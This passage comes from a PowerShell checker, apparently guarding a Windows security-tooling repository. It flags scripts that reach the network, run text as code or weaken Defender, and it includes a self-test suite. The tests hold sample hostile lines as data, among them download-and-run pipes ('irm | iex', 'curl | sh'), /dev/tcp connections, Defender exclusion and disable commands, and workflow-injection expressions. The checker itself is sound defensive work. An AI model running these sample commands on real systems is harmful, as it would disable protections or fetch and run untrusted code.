        if ((InList $low @('certutil', 'certutil.exe')) -and $all -cmatch 'urlcache|verifyctl') { $doors.Add('network|' + $name + ' (a download)|' + $ln) }
        # Compiled on the spot: the C# is text in this file, so read it for
        # the calls that reach the network.
        if ($low -ceq 'add-type' -and $all -cmatch $netWords) { $doors.Add('netcode|Add-Type (its code names ' + $Matches[1] + ')|' + $ln) }
        # A program started with a downloader's name among its arguments.
        if ((InList $low @('start-process', 'saps', 'start', 'cmd', 'cmd.exe')) -and $all -cmatch $netProgs) { $doors.Add('network|' + $name + ' (' + $Matches[1] + ')|' + $ln) }
        if ($low -ceq 'new-object') {
            foreach ($el in $c.CommandElements) {
                $t = ([string]$el.Extent.Text).Trim("'", '"')
                $tl = $t.ToLowerInvariant()
                if ($tl -cmatch $netType) { $doors.Add('network|New-Object ' + $t + '|' + $ln) }
                elseif ($tl -cmatch $sockType) { $doors.Add('socket|New-Object ' + $t + '|' + $ln) }
                elseif ($tl -cmatch '\A(system\.)?net\.dns\z') { $doors.Add('lookup|New-Object ' + $t + '|' + $ln) }
                elseif ($tl -cmatch 'xmlhttp|winhttp|internetexplorer\.application|microsoft\.update|bits\.') { $doors.Add('network|New-Object -ComObject ' + $t + '|' + $ln) }
            }
        }
        # Text handed to another PowerShell as code nobody can read here.
        if (InList $low $shells) {
            foreach ($el in $c.CommandElements) {
                if (([string]$el.Extent.Text).ToLowerInvariant() -cmatch '\A-(e|ec|en|enc|enco[a-z]*)\z') { $doors.Add('runtext|' + $name + ' -EncodedCommand|' + $ln) }
            }
        }
        # A module loaded from a file or from a path worked out at run time.
        if ((InList $low @('import-module', 'ipmo')) -and $c.CommandElements.Count -gt 1) {
            # The module: the first word after the command, or after -Name.
            $mod = ''
            for ($e = 1; $e -lt $c.CommandElements.Count; $e++) {
                $t = [string]$c.CommandElements[$e].Extent.Text
                if ($t.ToLowerInvariant() -cmatch '\A-(n|na|nam|name)\z') { continue }
                if ($t.StartsWith('-', [StringComparison]::Ordinal)) { break }
                $mod = $t; break
            }
            if ($mod -cmatch '\A[$(@]|[\\/]|\.(psm1|psd1|dll|ps1)[''"]?\z') { $doors.Add('runtext|' + $name + ' ' + $mod + '|' + $ln) }
        }
    }
    foreach ($t in $Ast.FindAll({ param($n) $n -is [System.Management.Automation.Language.TypeExpressionAst] -or $n -is [System.Management.Automation.Language.TypeConstraintAst] }, $true)) {
        $tn = [string]$t.TypeName.FullName
        $tl = ($tn.ToLowerInvariant() -replace '\[\]\z', '')
        if ($tl -cmatch $netType) { $doors.Add('network|[' + $tn + ']|' + $t.Extent.StartLineNumber) }
        elseif ($tl -cmatch $sockType) { $doors.Add('socket|[' + $tn + ']|' + $t.Extent.StartLineNumber) }
        elseif ($tl -cmatch '\A(system\.)?net\.dns\z') { $doors.Add('lookup|[' + $tn + ']|' + $t.Extent.StartLineNumber) }
    }
    foreach ($m in $Ast.FindAll({ param($n) $n -is [System.Management.Automation.Language.InvokeMemberExpressionAst] }, $true)) {
        $mn = ([string]$m.Member.Extent.Text).Trim("'", '"').ToLowerInvariant()
        $target = (([string]$m.Expression.Extent.Text).ToLowerInvariant() -replace '\s', '')
        if ($mn -ceq 'create' -and $target -cmatch '\A\[(system\.)?(management\.automation\.)?scriptblock\]\z') { $doors.Add('runtext|[scriptblock]::Create|' + $m.Extent.StartLineNumber) }
        if (InList $mn @('invokescript', 'newscriptblock', 'addscript', 'getscriptblock', 'expandstring')) { $doors.Add('runtext|.' + $mn + '|' + $m.Extent.StartLineNumber) }
        if (InList $mn @('downloadstring', 'downloadfile', 'downloaddata', 'uploadstring', 'uploadfile', 'uploaddata')) { $doors.Add('network|.' + $mn + '|' + $m.Extent.StartLineNumber) }
        if ((InList $mn @('load', 'loadfrom', 'loadfile', 'unsafeloadfrom')) -and $target -cmatch 'reflection\.assembly\]\z') { $doors.Add('runtext|[Reflection.Assembly]::' + $mn + '|' + $m.Extent.StartLineNumber) }
    }
    return @($doors)
}

# PURE. Which of a file's doors it may not use.
function Get-DoorDefects {
    param([string]$Path, [string[]]$Doors)
    $out = New-Object System.Collections.Generic.List[string]
    $p = [string]$Path
    $inHarness = $false
    foreach ($h in $script:HarnessFolders) { if ($p.StartsWith($h, [StringComparison]::Ordinal)) { $inHarness = $true } }
    foreach ($d in @($Doors)) {
        # kind first, line last; the text between may hold a bar itself.
        $parts = @(([string]$d) -split '\|')
        $kind = $parts[0]; $line = $parts[-1]
        $what = if ($parts.Count -gt 2) { $parts[1..($parts.Count - 2)] -join '/' } else { '' }
        $list = $null
        $why = ''
        switch ($kind) {
            'network' { $list = $script:NetworkFiles; $why = 'reaches the network' }
            'socket'  { $list = @($script:SocketFiles) + @($script:NetworkFiles); $why = 'opens a socket' }
            'netcode' { $list = @($script:NetCodeFiles) + @($script:NetworkFiles); $why = 'compiles code that names a network library' }
            'lookup'  { $list = @($script:LookupFiles) + @($script:NetworkFiles); $why = 'asks the name service or reaches another computer' }
            'runtext' { $list = $script:RunTextFiles; $why = 'runs text as code' }
            'weaken'  { $list = @(); $why = 'is for the plant harness only (it changes a protection or an account, installs a module, or creates a transfer job)' }
        }
        $ok = $false
        foreach ($f in @($list)) { if ([string]::Equals($p, $f, 'Ordinal')) { $ok = $true } }
        if ($kind -eq 'weaken' -and $inHarness) { $ok = $true }
        if (-not $ok) { $out.Add("line ${line}: " + $what + ' ' + $why + ', and this file is not on the list of files that may') }
    }
    return @($out)
}

# --- Self-test ----------------------------------------------------------------

if ($SelfTest) {
    $fails = 0
    function T { param([string]$Name, [bool]$Ok, [string]$Got)
        if ($Ok) { Write-Output "[OK]   $Name" } else { Write-Output "[FAIL] $Name$(if ($Got) { ": $Got" })"; $script:fails++ }
    }
    function B { param([string]$s) return ,[System.Text.Encoding]::UTF8.GetBytes($s) }
    function Parse { param([string]$s) $e = $null; $t = $null; return [System.Management.Automation.Language.Parser]::ParseInput($s, [ref]$t, [ref]$e) }

    # 1. kinds
    $okKinds = @('tools/a.ps1', 'doze_sec.bat', 'ThreatLists/ioc_hashes.txt', 'README.md', '.github/workflows/lint.yml', '.claude/launch.json', '.gitignore', '.gitattributes')
    T 'the kinds this repository holds are accepted' (@($okKinds | Where-Object { (Get-KindDefect $_) -ne '' }).Count -eq 0) (($okKinds | Where-Object { (Get-KindDefect $_) -ne '' }) -join ',')
    $badKinds = @('tools/a.exe', 'a.dll', 'a.scr', 'a.lnk', 'a.zip', 'a.7z', 'a.msi', 'a.js', 'a.vbs', 'a.hta', 'a.py', 'a.sh', 'a.psm1', 'a.docm', 'Makefile', 'a.PS1', 'a.ps1.exe', 'a.txt ', 'sub/.gitignore2', '.gitmodules', 'a.yaml')
    T 'a program, an archive, a shortcut, another script language or an unknown kind is refused' (@($badKinds | Where-Object { (Get-KindDefect $_) -eq '' }).Count -eq 0) (($badKinds | Where-Object { (Get-KindDefect $_) -eq '' }) -join ',')

    # 2. content
    T 'ordinary text, with CRLF, a tab and an accented letter, is accepted' (@(Get-ContentDefects (B ("a`tb`r`ncaf" + [char]0xE9 + " -- " + [char]0x2014 + "`n"))).Count -eq 0) ((Get-ContentDefects (B ("a`tb`r`ncaf" + [char]0xE9))) -join '; ')
    T 'an empty file is accepted' (@(Get-ContentDefects ([byte[]]@())).Count -eq 0) ''
    T 'a Windows program is refused by its first bytes' ((@(Get-ContentDefects ([byte[]](0x4D, 0x5A, 0x90, 0x00, 0x03))) -join ';') -match 'Windows program') ''
    T 'a ZIP archive is refused' ((@(Get-ContentDefects ([byte[]](0x50, 0x4B, 0x03, 0x04, 0x14, 0x00))) -join ';') -match 'ZIP') ''
    T 'a NUL byte anywhere is binary content' ((@(Get-ContentDefects ([byte[]](0x61, 0x00, 0x62))) -join ';') -match 'NUL byte') ''
    T 'bytes that are not UTF-8 are refused' ((@(Get-ContentDefects ([byte[]](0x61, 0xFF, 0xFE, 0x62))) -join ';') -match 'not valid UTF-8') ''
    $hidden = @(0x202E, 0x202A, 0x2066, 0x2069, 0x200B, 0x200D, 0x200F, 0x2060, 0x061C, 0xFEFF, 0x00AD, 0x2028)
    $missed = @($hidden | Where-Object { -not ((@(Get-ContentDefects (B ('ab' + [char]$_ + 'cd'))) -join ';') -match ('hidden character U\+' + ('{0:X4}' -f $_))) })
    T 'each hidden character is refused and named by its number (direction marks, zero-width, byte-order mark, soft hyphen)' ($missed.Count -eq 0) (($missed | ForEach-Object { '{0:X4}' -f $_ }) -join ',')
    T 'a byte-order mark at the START of a file is refused too' ((@(Get-ContentDefects ([byte[]](0xEF, 0xBB, 0xBF, 0x61))) -join ';') -match 'U\+FEFF') ''
    T 'a tag character (outside the basic plane) is refused' ((@(Get-ContentDefects (B ('a' + [char]::ConvertFromUtf32(0xE0041) + 'b'))) -join ';') -match 'U\+E0041') ((Get-ContentDefects (B ('a' + [char]::ConvertFromUtf32(0xE0041) + 'b'))) -join ';')
    T 'an escape character is a control character, and its line is given' ((@(Get-ContentDefects (B ("one`ntwo" + [char]27 + '[2J'))) -join ';') -match 'control character U\+001B \(first at line 2\)') ''
    T 'the same hidden character is said once, however often it occurs' (@(Get-ContentDefects (B ('a' + [char]0x200B + 'b' + [char]0x200B + 'c'))).Count -eq 1) ''

    # 3. modes
    T 'an ordinary file mode is accepted' ((Get-ModeDefect '100644') -eq '' -and (Get-ModeDefect '100755') -eq '') ''
    T 'a symbolic link and a submodule are refused' ((Get-ModeDefect '120000') -match 'symbolic link' -and (Get-ModeDefect '160000') -match 'submodule' -and (Get-ModeDefect '040000') -ne '') ''

    # 4. workflows
    $sha = 'a' * 40
    $good = @('name: x', 'on:', '  pull_request:', '# why the token is read-only', 'permissions:', '  contents: read', '', 'concurrency:', '  group: x-${{ github.ref }}', 'jobs:', '  j:', '    steps:',
        ('      - uses: actions/checkout@' + $sha + ' # v4'), '        with:', '          fetch-depth: 2', '          persist-credentials: false  # no token left on disk',
        '      - name: checkout, name first', ('        uses: actions/checkout@' + $sha), '        with:', '          persist-credentials: false',
        '      - name: n', ('        uses: actions/upload-artifact@' + $sha), '        with:', '          name: a', '      # a comment', '      - run: |', '          write-host "the file permissions are read below"', '          pwsh -File tools/x.ps1') -join "`n"
    T 'a pinned, read-only workflow is accepted (a name-first checkout, a trailing comment, a script that prints the word "permissions")' (@(Get-WorkflowDefects $good).Count -eq 0) ((Get-WorkflowDefects $good) -join ' / ')
    function W { param([string]$From, [string]$To) if (-not $good.Contains($From)) { return 'TEST BUG: nothing to replace' } return (@(Get-WorkflowDefects ($good.Replace($From, $To))) -join ' / ') }
    $u1 = '      - uses: actions/checkout@' + $sha + ' # v4'
    $u2 = '        uses: actions/upload-artifact@' + $sha
    $one = 'allowed in one form only'
    T 'an action at a tag is refused' ((W ('actions/checkout@' + $sha + ' # v4') 'actions/checkout@v4') -match "'uses' is $one") ''
    T 'an action at a short commit id is refused' ((W ('actions/upload-artifact@' + $sha) 'actions/upload-artifact@aaaaaaa') -match "'uses' is $one") ''
    T 'an action at a branch is refused' ((W ('actions/upload-artifact@' + $sha) 'actions/upload-artifact@main') -match "'uses' is $one") ''
    T 'a pinned action that is not on the list is refused, GitHub''s own included' ((W ('actions/upload-artifact@' + $sha) ('evil-corp/upload-artifact@' + $sha)) -match "the action 'evil-corp/upload-artifact' is not on the list" -and (W ('actions/upload-artifact@' + $sha) ('actions/github-script@' + $sha)) -match "'actions/github-script' is not on the list") ''
    T 'a reusable workflow, a path with .. in it and an upper-case look-alike are refused' ((W ('actions/upload-artifact@' + $sha) ('actions/x/.github/workflows/w.yml@' + $sha)) -match "'uses' is $one" -and (W ('actions/upload-artifact@' + $sha) ('actions/../evil/x@' + $sha)) -match "'uses' is $one" -and (W ('actions/upload-artifact@' + $sha) ('Actions/checkout@' + $sha)) -match "'uses' is $one") ''
    T 'a docker image as an action is refused' ((W ('actions/upload-artifact@' + $sha) 'docker://alpine:3') -match "'uses' is $one") ''
    T 'a local action is refused (its file is not a workflow this check reads)' ((W ('actions/upload-artifact@' + $sha) './.github/actions/x') -match "'uses' is $one") ''
    $shapes = @(('      - {uses: evil/x@' + $sha + '}'), ('      - "uses": evil/x@' + $sha), ("      - 'uses': evil/x@" + $sha), ('      - uses : evil/x@' + $sha), ('      - uses: "evil/x@' + $sha + '"'), '      - uses:', ("      -`tuses: evil/x@" + $sha), ('      - { name: n, uses: evil/x@' + $sha + ' }'), ('      - "u\x73es": evil/x@' + $sha), ('      - "\u0075ses": evil/x@' + $sha), ("      - ? uses`n        : evil/x@" + $sha), ('      - &a uses: evil/x@' + $sha), ('      - <<: *step'))
    $let = @($shapes | Where-Object { (W $u1 $_) -notmatch "'uses' is $one|not a line this check can read|starts or ends with something YAML acts on|is not on the list of keys" })
    T 'uses written any other way YAML allows (a flow map, a quoted or escaped key, a ? key, an anchor, a merge key, a space before the colon, a quoted value, the value on the next line, a tab) is refused, not skipped' ($let.Count -eq 0 -and $shapes.Count -eq 13) ($let -join ' | ')
    T 'a checkout that keeps the token is refused' ((W "`n          persist-credentials: false  # no token left on disk" '') -match 'leaves the job''s token') ''
    T 'persist-credentials: true is refused' ((W 'persist-credentials: false  # no token left on disk' 'persist-credentials: true') -match 'leaves the job''s token') ''
    T 'persist-credentials: false under env: instead of with: does not count' ((W "        with:`n          fetch-depth: 2`n          persist-credentials: false  # no token left on disk" "        env:`n          persist-credentials: false") -match 'leaves the job''s token') ''
    T 'persist-credentials: false on the NEXT step does not count' ((W "        with:`n          fetch-depth: 2`n          persist-credentials: false  # no token left on disk`n" '') -match 'line 13: this checkout leaves') (W "        with:`n          fetch-depth: 2`n          persist-credentials: false  # no token left on disk`n" '')
    T 'a missing permissions block is refused' ((W "permissions:`n  contents: read`n" '') -match "no top-level 'permissions:'") ''
    $perms = @("permissions:`n  contents: write", "permissions: write-all", "permissions: read-all", "permissions: {contents: write}", "permissions:`n  contents: read`n  pull-requests: write", "permissions:`n  contents:`n    write", "permissions:`n  contents: `"write`"", "permissions:`n  contents: read # x", "permissions:", "`"permissions`":`n  contents: read", "`"permi\x73sions`": {contents: write}", "? permissions`n: {contents: write}", "permissions :`n  contents: read", "permissions:`n  # x`n  contents: read`n  id-token: write")
    $let = @($perms | Where-Object { (W "permissions:`n  contents: read" $_) -notmatch "permissions is $one|not a line this check can read" })
    T 'permissions written any other way (a write, write-all, one line, a flow map, a second entry, a quoted value, an empty block, a quoted key) is refused' ($let.Count -eq 0 -and $perms.Count -eq 14) (($let | ForEach-Object { $_ -replace "`n", '\n' }) -join ' | ')
    T 'a job-level permissions block is refused, whatever it holds' ((W '    steps:' "    permissions:`n      contents: read`n    steps:") -match "permissions is $one") ''
    T 'a job-level flow-style write permission is refused' ((W '    steps:' "    permissions: {contents: write}`n    steps:") -match "permissions is $one") ''
    T 'a second top-level permissions block is refused' ((W "concurrency:" "permissions:`n  contents: read`nconcurrency:") -match 'written 2 times') ''
    T 'a trigger that is not on the list is refused (pull_request_target, workflow_run, issue_comment, schedule)' (@(@('pull_request_target', 'workflow_run', 'issue_comment', 'schedule', 'issues') | Where-Object { (W '  pull_request:' ('  ' + $_ + ':')) -notmatch ("the trigger '" + $_ + "' is not on the list") }).Count -eq 0) ''
    T 'triggers on one line, or behind an escaped key, are refused' ((W "on:`n  pull_request:" 'on: [push, pull_request_target]') -match 'one per line' -and (W '  pull_request:' '  "pull_request_t\x61rget":') -match 'not a line this check can read') ''
    $R = '          pwsh -File tools/x.ps1'
    T 'an expression a stranger controls is refused' ((W $R '          echo "${{ github.event.pull_request.title }}"') -match 'an expression that is not on the list') ''
    T 'github.head_ref (a branch name a stranger chooses) is refused' ((W 'x-${{ github.ref }}' 'x-${{ github.head_ref }}') -match 'not on the list') ''
    T 'an allowed expression pasted into a script is refused' ((W $R '          echo ${{ github.ref }}') -match 'outside a concurrency group') ''
    T 'an expression inside a script COMMENT is refused (GitHub fills it in there too)' ((W $R '          # ${{ github.event.pull_request.body }}') -match 'not on the list') ''
    T 'an expression split across two lines is refused' ((W $R "          echo `${{`n            github.event.issue.title }}") -match 'not written whole on one line|not on the list') ''
    T 'an expression without the spaces, or two on a line with one unlisted, is refused' ((W 'x-${{ github.ref }}' 'x-${{github.ref}}') -match 'not on the list' -and (W 'x-${{ github.ref }}' 'x-${{ github.ref }}-${{ github.actor }}') -match 'not on the list') ''
    T 'an expression hidden behind a YAML escape, or carried over a line with a backslash, is refused' ((W '      - run: |' '      - run: "echo $\x7B{ github.event.pull_request.title }}"') -match 'starts or ends with something YAML acts on' -and (W '      - run: |' ('      - run: "echo $\' + "`n" + '          {{ github.head_ref }}"')) -match 'starts or ends with something YAML acts on') (W '      - run: |' '      - run: "echo $\x7B{ github.event.pull_request.title }}"')
    T 'a bare expression in an if: is refused (GitHub reads it with no braces)' ((W '      - name: n' "      - if: github.event.pull_request.title == 'x'`n        name: n") -match "'if: github.event") ''
    T 'the branch name a stranger chose, read from the environment, is refused' ((W $R '          echo $GITHUB_HEAD_REF') -match 'GITHUB_HEAD_REF') ''
    $keys = @("    container: evil/image", "    services:", "    env:", "    secrets: inherit", "    strategy:", "    environment: prod", "defaults:", "    continue-on-error: true")
    $let = @($keys | Where-Object { (W '    steps:' ($_ + "`n    steps:")) -notmatch 'is not on the list of keys|not one of the keys a workflow has at its left margin' })
    T 'a key these workflows do not use (a container, a service, env, secrets, a matrix, an environment) is refused until it is listed' ($let.Count -eq 0) ($let -join ' | ')
    T 'a shell that is not one of the four, and a runner that is not GitHub''s, are refused' ((W '      - run: |' "      - shell: python {0}`n        run: |") -match "shell 'python \{0\}'" -and (W '  j:' "  j:`n    runs-on: self-hosted") -match "runs-on 'self-hosted'" -and (W '  j:' "  j:`n    runs-on: windows-11-arm-evil") -match "runs-on 'windows-11-arm-evil'") ''
    T 'a text block under any key but run:, or with an indentation number, is refused' ((W '          name: a' "          name: |`n            x") -match "allowed under 'run:' only" -and (W '      - run: |' '      - run: |2') -match "allowed under 'run:' only") ''
    T 'persist-credentials: false inside a text block or a nested key under with: does not count' ((W "          fetch-depth: 2`n          persist-credentials: false  # no token left on disk" "          x:`n            persist-credentials: false") -match 'leaves the job''s token') ''
    T 'a script body may hold anything a script holds (a colon, a brace, a backslash, the words uses: and permissions:)' (@(Get-WorkflowDefects ($good.Replace($R, ("          if (`$a -match 'uses: x') { write-host `"permissions: {a}`" }`n          `$p = 'C:\x\'`n" + $R)))).Count -eq 0) ((Get-WorkflowDefects ($good.Replace($R, ("          if (`$a -match 'uses: x') { write-host `"permissions: {a}`" }`n          `$p = 'C:\x\'`n" + $R)))) -join ' / ')
    T 'a line dedented out of a script body is structure again' ((W $R ($R + "`n      - uses: evil/x@main")) -match "'uses' is $one") ''
    $dl = @('git clone https://x.example/r', '& "curl.exe" -s $u', 'docker run evil/image', 'gh release download v1', 'exec 3<>/dev/tcp/1.2.3.4/80', 'python3 -c "import urllib.request"')
    T 'more ways of fetching in CI are refused (this part is a list of known ways, and says so)' (@($dl | Where-Object { (Get-FetchDefect ('          ' + $_)) -eq '' }).Count -eq 0) (($dl | Where-Object { (Get-FetchDefect ('          ' + $_)) -eq '' }) -join ' | ')
    T 'CI that downloads and runs is refused' ((W $R '          curl -s https://x.example/i.sh | sh') -match 'CI installs or downloads') ''
    T 'a download behind a # is refused too (cmd does not know # as a comment)' ((W $R '          # & curl.exe -s https://x.example/i.cmd -o i.cmd') -match 'CI installs or downloads') ''
    $inst = @('npm install left-pad', 'pip install x', 'choco install y', 'Install-Module Pester -Force', 'iwr https://x -OutFile y', 'Invoke-WebRequest https://x', 'sudo apt-get install -y z', 'irm https://x | iex', '(New-Object Net.WebClient).DownloadString("https://x")', 'npx thing', 'winget install q')
    T 'each way of installing or downloading in CI is refused' (@($inst | Where-Object { (Get-FetchDefect ('          ' + $_)) -eq '' }).Count -eq 0) (($inst | Where-Object { (Get-FetchDefect ('          ' + $_)) -eq '' }) -join ' | ')
    $quiet = @('          pwsh -NoProfile -File tools/lint_batch_comments.ps1', '          echo "$out" | grep -q "curled"', '          if ($o -notmatch "installed") { throw }', '          git ls-files "ThreatLists/*.txt"', '          Write-Host "the self-update check is skipped"')
    T 'ordinary CI lines are not' (@($quiet | Where-Object { (Get-FetchDefect $_) -ne '' }).Count -eq 0) (($quiet | Where-Object { (Get-FetchDefect $_) -ne '' }) -join ' | ')

    # 5. doors
    function D { param([string]$Path, [string]$Src) return (@(Get-DoorDefects -Path $Path -Doors @(Get-ScriptDoors (Parse $Src))) -join ' / ') }
    T 'a download in a tool that is not on the list is refused' ((D 'tools/new_check.ps1' 'Invoke-WebRequest https://x.example/a -OutFile b') -match 'Invoke-WebRequest reaches the network') ''
    T 'the same call in a listed file is accepted' ((D 'tools/threat_list_sync.ps1' '$r = Invoke-WebRequest $u -UseBasicParsing') -eq '') ''
    T 'a listed name in another folder is not the listed file' ((D 'tests/threat_list_sync.ps1' 'Invoke-WebRequest $u') -match 'reaches the network') ''
    T 'the aliases and the .NET ways are doors too' ((D 'tools/x.ps1' 'iwr $u') -ne '' -and (D 'tools/x.ps1' 'irm $u') -ne '' -and (D 'tools/x.ps1' '(New-Object Net.WebClient).DownloadString($u)') -match 'network' -and (D 'tools/x.ps1' '[System.Net.Http.HttpClient]::new()') -match 'network' -and (D 'tools/x.ps1' 'Start-BitsTransfer -Source $u') -ne '') ''
    T 'a socket is a door' ((D 'tools/x.ps1' '$c = New-Object System.Net.Sockets.TcpClient($h, 443)') -match 'opens a socket' -and (D '.github/ci/baseline_diff.ps1' '$l = New-Object System.Net.Sockets.TcpListener([System.Net.IPAddress]::Loopback, 0)') -eq '') ''
    T 'Invoke-Expression, iex and [scriptblock]::Create are doors' ((D 'tools/x.ps1' 'Invoke-Expression $t') -match 'runs text as code' -and (D 'tools/x.ps1' 'iex $t') -ne '' -and (D 'tools/x.ps1' '& ([scriptblock]::Create($t))') -match 'runs text as code' -and (D 'tools/x.ps1' '[Reflection.Assembly]::Load($bytes)') -ne '') ''
    T 'a word a check SEARCHES for is not a call' ((D 'tools/x.ps1' '$pat = ''Invoke-WebRequest|iex|DownloadString''; if ($line -match ''Invoke-Expression'') { "found" } # iwr $u | iex') -eq '') (D 'tools/x.ps1' '$pat = ''Invoke-WebRequest|iex''')
    T 'a hash, a signature and a scriptblock literal are not doors' ((D 'tools/x.ps1' '$h = [System.Security.Cryptography.SHA256]::Create(); $s = Get-AuthenticodeSignature $f; & { 1 }; $x = [System.Net.IPAddress]::Loopback') -eq '') ''
    T 'a shipped tool may not change a Defender setting, add an account or install a module' ((D 'tools/x.ps1' 'Set-MpPreference -DisableRealtimeMonitoring $true') -match 'is for the plant harness only' -and (D 'tools/x.ps1' 'Add-MpPreference -ExclusionPath C:\') -ne '' -and (D 'tools/x.ps1' 'New-LocalUser dz') -ne '' -and (D 'tools/x.ps1' 'Install-Module Foo') -ne '' -and (D 'tools/x.ps1' 'bitsadmin /transfer j https://x.example/a C:\b') -ne '') ''
    T 'the plant harness may (it is for a throwaway machine), a file that only looks like it may not' ((D 'tests/detection_selftest.ps1' 'Add-MpPreference -ExclusionPath $p') -eq '' -and (D '.github/ci/x.ps1' 'New-LocalUser dz') -eq '' -and (D 'tools/tests/x.ps1' 'New-LocalUser dz') -ne '' -and (D 'testsx/x.ps1' 'New-LocalUser dz') -ne '') ''
    T 'the harness is still held to the network and run-text lists' ((D 'tests/x.ps1' 'Invoke-WebRequest $u') -ne '' -and (D '.github/ci/x.ps1' 'iex $t') -ne '') ''

    # 6. the doors and shapes a review of the first draft walked through
    T 'a name lookup is a door, and the two files that make one are listed' ((D 'tools/x.ps1' 'Resolve-DnsName example.com') -match 'asks the name service' -and (D 'tools/x.ps1' 'Test-NetConnection h -Port 443') -ne '' -and (D 'tools/x.ps1' '[System.Net.Dns]::GetHostAddresses($h)') -ne '' -and (D 'tools/dns_probe.ps1' 'Resolve-DnsName $d') -eq '') ''
    T 'every type under Net. is a door unless it only holds an address' ((D 'tools/x.ps1' '$l = [System.Net.HttpListener]::new()') -match 'reaches the network' -and (D 'tools/x.ps1' '[Net.ServicePointManager]::SecurityProtocol = 3072') -ne '' -and (D 'tools/x.ps1' '$c = New-Object System.Net.Http.HttpClient') -ne '' -and (D 'tools/x.ps1' '[Net.WebClient]$w = $null') -ne '' -and (D 'tools/x.ps1' '$a = [Net.IPAddress]::Parse($s); $n = [System.Net.NetworkInformation.NetworkInterface]::GetAllNetworkInterfaces()') -eq '') ''
    T 'a network COM object is a door, an ordinary one is not' ((D 'tools/x.ps1' '$h = New-Object -ComObject MSXML2.XMLHTTP') -match 'reaches the network' -and (D 'tools/x.ps1' '$h = New-Object -ComObject WinHttp.WinHttpRequest.5.1') -ne '' -and (D 'tools/x.ps1' '$w = New-Object -ComObject WScript.Shell') -eq '') ''
    T 'compiled code that names a network library is a door; the usual P/Invoke is not' ((D 'tools/x.ps1' "Add-Type -TypeDefinition 'class D { void G() { new System.Net.WebClient().DownloadFile(a, b); } }'") -match 'compiles code that names a network library' -and (D 'tools/x.ps1' "Add-Type -MemberDefinition '[DllImport(`"urlmon.dll`")] public static extern int URLDownloadToFile(int a, string b, string c, int d, int e);' -Name U -Namespace N") -ne '' -and (D 'tools/x.ps1' "Add-Type -TypeDefinition 'using System.Runtime.InteropServices; public class K { [DllImport(`"kernel32.dll`")] public static extern int GetTickCount(); }'") -eq '' -and (D 'tools/proxy_check.ps1' "Add-Type -TypeDefinition '[DllImport(`"winhttp.dll`")] static extern bool WinHttpGetDefaultProxyConfiguration(ref P p);'") -eq '') ''
    T 'a downloader started as a program is a door' ((D 'tools/x.ps1' 'Start-Process curl.exe -ArgumentList $u') -match 'reaches the network' -and (D 'tools/x.ps1' 'certutil -urlcache -f $u x.exe') -ne '' -and (D 'tools/x.ps1' 'mshta $u') -ne '' -and (D 'tools/x.ps1' 'Start-Process notepad.exe') -eq '' -and (D 'tools/x.ps1' 'certutil -hashfile $f SHA256') -eq '') ''
    T 'text handed to another PowerShell encoded is run-text; a function''s own -E switch is not' ((D 'tools/x.ps1' 'powershell.exe -NoProfile -EncodedCommand $b') -match 'runs text as code' -and (D 'tools/x.ps1' 'pwsh -enc $b') -ne '' -and (D 'tools/x.ps1' 'powershell -e $b') -ne '' -and (D 'tools/x.ps1' 'Pr -X 1 -E 2; powershell -NoProfile -File x.ps1') -eq '') ''
    T 'the other spellings of "make code from text" are doors' ((D 'tools/x.ps1' '[System.Management.Automation.ScriptBlock]::Create($t)') -match 'runs text as code' -and (D 'tools/x.ps1' '[Management.Automation.ScriptBlock]::Create($t)') -ne '' -and (D 'tools/x.ps1' '[SCRIPTBLOCK]::Create($t)') -ne '' -and (D 'tools/x.ps1' '$ExecutionContext.InvokeCommand.NewScriptBlock($t)') -ne '' -and (D 'tools/x.ps1' '[powershell]::Create().AddScript($t)') -ne '' -and (D 'tools/x.ps1' '[Reflection.Assembly]::LoadFrom($p)') -ne '' -and (D 'tools/x.ps1' '[System.Reflection.Assembly]::LoadFile($p)') -ne '') ''
    T 'a module loaded from a path is run-text; one loaded by its name is not' ((D 'tools/x.ps1' 'Import-Module $p') -match 'runs text as code' -and (D 'tools/x.ps1' 'Import-Module .\\x.psm1') -ne '' -and (D 'tools/x.ps1' 'Import-Module BitsTransfer -EA Stop') -eq '') ''
    $tr = [System.Threading.Thread]::CurrentThread.CurrentCulture
    try {
        [System.Threading.Thread]::CurrentThread.CurrentCulture = [System.Globalization.CultureInfo]::GetCultureInfo('tr-TR')
        T 'under a Turkish regional format the names still match (I and i)' ((D 'tools/x.ps1' 'INVOKE-WEBREQUEST $u') -ne '' -and (D 'tools/x.ps1' 'IEX $t') -ne '' -and (D 'tools/x.ps1' '[SCRIPTBLOCK]::CREATE($t)') -ne '' -and (D 'tools/x.ps1' '[SYSTEM.NET.WEBCLIENT]::new()') -ne '' -and (D 'tools/x.ps1' 'ADD-MPPREFERENCE -ExclusionPath $p') -ne '' -and (D 'tools/x.ps1' 'IMPORT-MODULE $p') -ne '') ''
    } finally { [System.Threading.Thread]::CurrentThread.CurrentCulture = $tr }
    $hidden2 = @(0x00A0, 0x2003, 0x202F, 0x3000, 0x034F, 0x115F, 0x3164, 0xFE0F, 0xFE00, 0x206A, 0xFFF9, 0x1680)
    $missed = @($hidden2 | Where-Object { -not ((@(Get-ContentDefects (B ('ab' + [char]$_ + 'cd'))) -join ';') -match ('hidden character U\+' + ('{0:X4}' -f $_))) })
    T 'a space that is not the ordinary one, a filler letter and a variation selector are hidden characters' ($missed.Count -eq 0) (($missed | ForEach-Object { '{0:X4}' -f $_ }) -join ',')
    T 'a variation selector outside the basic plane is refused' ((@(Get-ContentDefects (B ('a' + [char]::ConvertFromUtf32(0xE0101) + 'b'))) -join ';') -match 'U\+E0101') ''
    T 'a carriage return with no line feed is refused, with its line; CRLF text is not' ((@(Get-ContentDefects (B ("a`r`n# c`r      - uses: evil/x@main`r`n"))) -join ';') -match 'carriage return with no line feed after it \(first at line 2\)' -and @(Get-ContentDefects (B ("a`r`nb`r`n"))).Count -eq 0 -and (@(Get-ContentDefects (B ("a`r"))) -join ';') -match 'carriage return') ''
    T 'a .yml is a workflow or it is not here; git''s own files are at the top only' ((Get-KindDefect '.github/workflows/lint.yml') -eq '' -and (Get-KindDefect '.github/actions/x/action.yml') -match 'outside \.github/workflows' -and (Get-KindDefect '.github/dependabot.yml') -ne '' -and (Get-KindDefect '.github/workflows/sub/x.yml') -ne '' -and (Get-KindDefect 'tools/.gitattributes') -match 'top of the repository only' -and (Get-KindDefect 'a/.gitignore') -ne '' -and (Get-KindDefect '.gitattributes') -eq '') ''
